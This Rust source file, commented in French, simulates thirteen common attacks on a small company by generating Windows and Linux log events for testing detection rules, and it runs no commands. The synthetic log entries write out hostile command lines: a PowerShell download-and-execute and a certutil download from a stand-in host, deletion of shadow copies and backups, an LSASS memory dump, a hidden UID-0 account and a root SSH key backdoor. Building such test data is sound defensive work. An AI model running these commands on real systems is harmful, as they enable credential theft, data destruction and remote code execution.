//! Treize attaques courantes contre une petite entreprise. Chacune produit les
//! traces que Windows ou Linux laisseraient : aucune commande n'est exécutée.

use crate::*;

pub struct Attaque {
    pub cle: &'static str,
    pub titre: &'static str,
    /// Ce qui se passe, en une phrase, pour la démonstration.
    pub recit: &'static str,
    /// Niveau attendu : 1 = une question, 2 = urgence.
    pub niveau: i64,
    /// L'attaque est reconnue si l'une de ces règles s'est déclenchée.
    pub regles: &'static [&'static str],
    pub jouer: fn(&mut Alea, i64) -> Vec<Fait>,
}

const DEHORS: &str = "203.0.113.47";
/// Contenu sans effet : la partie encodée ne contient que « Write-Host essai ».
const ENCODE: &str = "powershell.exe -NoP -W Hidden -Enc VwByAGkAdABlAC0ASABvAHMAdAAgAGUAcwBzAGEAaQA=";

pub const ATTAQUES: [Attaque; 13] = [
    Attaque {
        cle: "rancongiciel",
        titre: "Rançongiciel arrivé par une facture piégée",
        recit: "Sandrine ouvre une fausse facture : Word lance un script caché, coupe l'antivirus, puis efface les sauvegardes.",
        niveau: 2,
        regles: &["NX-PRO-10", "NX-PRG-06", "NX-COR-01"],
        jouer: rancongiciel,
    },
    Attaque {
        cle: "mot-de-passe",
        titre: "Mot de passe deviné sur le site Internet",
        recit: "Un pirate essaie des dizaines de mots de passe, finit par entrer, et se crée un compte caché.",
        niveau: 2,
        regles: &["NX-CON-03", "NX-CPT-03", "NX-COR-01"],
        jouer: mot_de_passe_devine,
    },
    Attaque {
        cle: "pulverisation",
        titre: "Un même mot de passe essayé sur tous les comptes",
        recit: "Depuis un poste déjà compromis, quelqu'un essaie « Printemps2026! » sur douze comptes.",
        niveau: 1,
        regles: &["NX-CON-02"],
        jouer: pulverisation,
    },
    Attaque {
        cle: "nuit",
        titre: "Connexion à 3 heures du matin",
        recit: "Le compte de Sandrine ouvre une session à distance sur le PC de la comptabilité, à 3 h 02.",
        niveau: 1,
        regles: &["NX-CON-05", "NX-CON-06"],
        jouer: connexion_de_nuit,
    },
    Attaque {
        cle: "compte-cache",
        titre: "Compte administrateur créé en pleine nuit",
        recit: "Un compte « support2 » apparaît et rejoint les administrateurs du serveur de fichiers.",
        niveau: 1,
        regles: &["NX-CPT-02", "NX-CPT-01"],
        jouer: compte_cache,
    },
    Attaque {
        cle: "demarrage",
        titre: "Virus installé au démarrage de Windows",
        recit: "Un programme caché s'inscrit pour se relancer à chaque ouverture de session.",
        niveau: 1,
        regles: &["NX-PRG-08", "NX-PRG-05"],
        jouer: demarrage,
    },
    Attaque {
        cle: "propagation",
        titre: "Le pirate saute d'un ordinateur à l'autre",
        recit: "Avec un compte administrateur volé, le même programme s'installe sur quatre machines en trois minutes.",
        niveau: 2,
        regles: &["NX-PRG-12", "NX-PRG-01", "NX-COR-02"],
        jouer: propagation,
    },
    Attaque {
        cle: "vol-identifiants",
        titre: "Vol des mots de passe en mémoire",
        recit: "Un outil copie la mémoire de Windows où se trouvent les mots de passe.",
        niveau: 2,
        regles: &["NX-PRG-10"],
        jouer: vol_identifiants,
    },
    Attaque {
        cle: "effacement",
        titre: "Traces effacées",
        recit: "Le journal de sécurité du serveur de fichiers est vidé.",
        niveau: 2,
        regles: &["NX-PRO-01"],
        jouer: effacement,
    },
    Attaque {
        cle: "antivirus",
        titre: "Antivirus coupé",
        recit: "La protection en temps réel est désactivée sur le PC des ventes, et le reste.",
        niveau: 1,
        regles: &["NX-PRO-02"],
        jouer: antivirus,
    },
    Attaque {
        cle: "cle-ssh",
        titre: "Porte dérobée sur le serveur du site",
        recit: "Une clé d'accès inconnue est ajoutée au compte root, un dimanche.",
        niveau: 1,
        regles: &["NX-CPT-04"],
        jouer: cle_ssh,
    },
    Attaque {
        cle: "telechargement",
        titre: "Outil de Windows détourné pour télécharger un virus",
        recit: "certutil, un outil légitime de Windows, télécharge un programme depuis Internet.",
        niveau: 2,
        regles: &["NX-PRG-07"],
        jouer: telechargement,
    },
    Attaque {
        cle: "tache",
        titre: "Tâche planifiée malveillante",
        recit: "Une tâche cachée relance un script toutes les heures.",
        niveau: 2,
        regles: &["NX-PRG-03", "NX-PRG-05"],
        jouer: tache,
    },
];

pub fn trouver(cle: &str) -> Option<&'static Attaque> {
    ATTAQUES.iter().find(|a| a.cle == cle)
}

fn rancongiciel(_: &mut Alea, t: i64) -> Vec<Fait> {
    let (m, qui) = (COMPTA, PARC[COMPTA].personne);
    let word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";
    vec![
        (m, lancement(t, qui, word, POWERSHELL, ENCODE)),
        (m, win(t + 2_000, "PowerShell", 4104, &[("Path", ""), ("Utilisateur", "MARTIN\\sandrine"), ("ScriptBlockText", "$c=New-Object Net.WebClient;IEX $c.DownloadString('http://192.0.2.66/a.ps1')")])),
        (m, integrite(t + 20_000, &[("type", "demarrage_auto"), ("fichier", "HKU\\MARTIN\\sandrine\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"), ("nom", "MajSysteme"), ("commande", "C:\\Users\\sandrine\\AppData\\Local\\Temp\\svch0st.exe")])),
        (m, win(t + 95_000, "Defender", 5001, &[("Utilisateur", "MARTIN\\sandrine")])),
        (m, lancement(t + 130_000, qui, "C:\\Users\\sandrine\\AppData\\Local\\Temp\\svch0st.exe", "C:\\Windows\\System32\\vssadmin.exe", "vssadmin.exe delete shadows /all /quiet")),
        (m, lancement(t + 131_000, qui, "C:\\Users\\sandrine\\AppData\\Local\\Temp\\svch0st.exe", "C:\\Windows\\System32\\wbadmin.exe", "wbadmin delete catalog -quiet")),
        (m, lancement(t + 132_000, qui, "C:\\Users\\sandrine\\AppData\\Local\\Temp\\svch0st.exe", "C:\\Windows\\System32\\bcdedit.exe", "bcdedit /set {default} recoveryenabled No")),
    ]
}

fn mot_de_passe_devine(a: &mut Alea, t: i64) -> Vec<Fait> {
    let mut v = vec![];
    let mut x = t;
    for i in 0..38 {
        let port = a.entre(30_000, 60_000);
        let qui = if i % 3 == 0 { "root" } else { "deploy" };
        v.push((WEB, linux(x, "sshd", format!("Failed password for {qui} from {DEHORS} port {port} ssh2"))));
        x += a.entre(2, 6) * 1000;
    }
    v.push((WEB, linux(x, "sshd", format!("Accepted password for deploy from {DEHORS} port 51122 ssh2"))));
    v.push((WEB, linux(x + 40_000, "sudo", "deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=/bin/bash".into())));
    v.push((WEB, linux(x + 90_000, "useradd", "new user: name=systemd-net, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0".into())));
    v.push((WEB, integrite(x + 100_000, &[("type", "compte_root"), ("fichier", "/etc/passwd"), ("cible", "systemd-net")])));
    v
}

fn pulverisation(a: &mut Alea, t: i64) -> Vec<Fait> {
    ["administrateur", "admin", "sandrine", "p.martin", "lea", "karim", "atelier", "adm-info", "compta", "direction", "scanner", "sauvegarde"]
        .iter()
        .enumerate()
        .map(|(i, c)| (FICHIERS, echec(t + i as i64 * 4_000 + a.entre(0, 900), c, PARC[ACCUEIL].ip, "3", i % 4 != 0)))
        .collect()
}

fn connexion_de_nuit(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(COMPTA, session(t, "sandrine", "198.51.100.12", "10")), (COMPTA, session(t + 2 * MINUTE, "sandrine", "198.51.100.12", "7"))]
}

fn compte_cache(_: &mut Alea, t: i64) -> Vec<Fait> {
    let par = ("SubjectUserName", "adm-info");
    vec![
        (FICHIERS, win(t, "Security", 4720, &[("TargetUserName", "support2"), par])),
        (FICHIERS, win(t + 1_000, "Security", 4722, &[("TargetUserName", "support2"), par])),
        (FICHIERS, win(t + 9_000, "Security", 4732, &[("TargetUserName", "Administrateurs"), ("TargetSid", "S-1-5-32-544"), ("MemberSid", "S-1-5-21-1004-1199"), ("MemberNom", "MARTIN\\support2"), par])),
    ]
}

fn demarrage(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(ACCUEIL, integrite(t, &[("type", "demarrage_auto"), ("fichier", "HKU\\MARTIN\\lea\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"), ("nom", "Updater"), ("commande", "wscript.exe //B C:\\Users\\lea\\AppData\\Roaming\\maj.vbs")]))]
}

fn propagation(_: &mut Alea, t: i64) -> Vec<Fait> {
    let mut v = vec![];
    for (i, m) in [ACCUEIL, ATELIER, VENTES, FICHIERS].into_iter().enumerate() {
        let x = t + i as i64 * 45_000;
        v.push((m, session(x, "adm-info", PARC[COMPTA].ip, "3")));
        v.push((m, win(x + 2_000, "System", 7045, &[("ServiceName", "PSEXESVC"), ("ImagePath", "%SystemRoot%\\PSEXESVC.exe"), ("ServiceType", "user mode service"), ("StartType", "demand start"), ("AccountName", "LocalSystem")])));
        v.push((m, lancement(x + 4_000, &format!("{}$", PARC[m].nom), "C:\\Windows\\PSEXESVC.exe", CMD, "cmd.exe /c C:\\Windows\\Temp\\u.exe")));
    }
    v
}

fn vol_identifiants(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(FICHIERS, lancement(t, "adm-info", CMD, "C:\\Windows\\System32\\rundll32.exe", "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 712 C:\\Windows\\Temp\\l.dmp full"))]
}

fn effacement(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(FICHIERS, win(t, "Security", 1102, &[("SubjectUserName", "adm-info"), ("SubjectDomainName", "MARTIN")]))]
}

fn antivirus(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(VENTES, win(t, "Defender", 5001, &[("Utilisateur", "MARTIN\\karim")]))]
}

fn cle_ssh(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(WEB, integrite(t, &[("type", "cle_ssh"), ("fichier", "/root/.ssh/authorized_keys"), ("cible", "root"), ("commentaire", "kali@kali")]))]
}

fn telechargement(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(VENTES, lancement(t, "karim", CMD, "C:\\Windows\\System32\\certutil.exe", "certutil -urlcache -split -f http://192.0.2.66/x.exe C:\\Users\\Public\\x.exe"))]
}

fn tache(_: &mut Alea, t: i64) -> Vec<Fait> {
    vec![(ATELIER, win(t, "Security", 4698, &[("SubjectUserName", "atelier"), ("TaskName", "\\Microsoft\\Windows\\Maj"), ("Commande", ENCODE)]))]
}
